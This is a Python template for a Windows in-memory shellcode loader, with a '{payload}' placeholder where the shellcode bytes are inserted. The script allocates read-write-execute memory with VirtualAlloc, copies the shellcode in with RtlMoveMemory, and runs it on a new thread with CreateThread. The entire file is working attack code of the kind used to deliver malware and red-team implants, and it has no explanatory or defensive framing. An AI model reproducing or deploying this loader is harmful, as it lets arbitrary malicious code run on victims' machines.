import ctypes

{payload}


# 2. Setup shortcuts for the Windows API libraries
kernel32 = ctypes.windll.kernel32

# 3. CRITICAL: Explicitly define types to prevent 64-bit pointer truncation
kernel32.VirtualAlloc.restype = ctypes.c_void_p  # Returns a 64-bit memory pointer
kernel32.VirtualAlloc.argtypes = [
    ctypes.c_void_p,
    ctypes.c_size_t,
    ctypes.c_ulong,
    ctypes.c_ulong,
]

kernel32.RtlMoveMemory.argtypes = [
    ctypes.c_void_p,
    ctypes.c_void_p,
    ctypes.c_size_t,
]  # Destination, Source, Size

kernel32.CreateThread.restype = ctypes.c_void_p
kernel32.CreateThread.argtypes = [
    ctypes.c_void_p,
    ctypes.c_size_t,
    ctypes.c_void_p,
    ctypes.c_void_p,
    ctypes.c_ulong,
    ctypes.c_void_p,
]

# 4. Allocate memory (MEM_COMMIT | MEM_RESERVE = 0x3000; PAGE_EXECUTE_READWRITE = 0x40)
ptr = kernel32.VirtualAlloc(0, len(buf), 0x3000, 0x40)

if not ptr:
    raise Exception("VirtualAlloc failed allocation.")

# 5. Copy shellcode into the allocated space safely
kernel32.RtlMoveMemory(ptr, buf, len(buf))

# 6. Create the thread to run the shellcode
handle = kernel32.CreateThread(0, 0, ptr, 0, 0, 0)

if not handle:
    raise Exception("CreateThread failed.")

# 7. Keep the script alive until the thread completes
kernel32.WaitForSingleObject(handle, -1)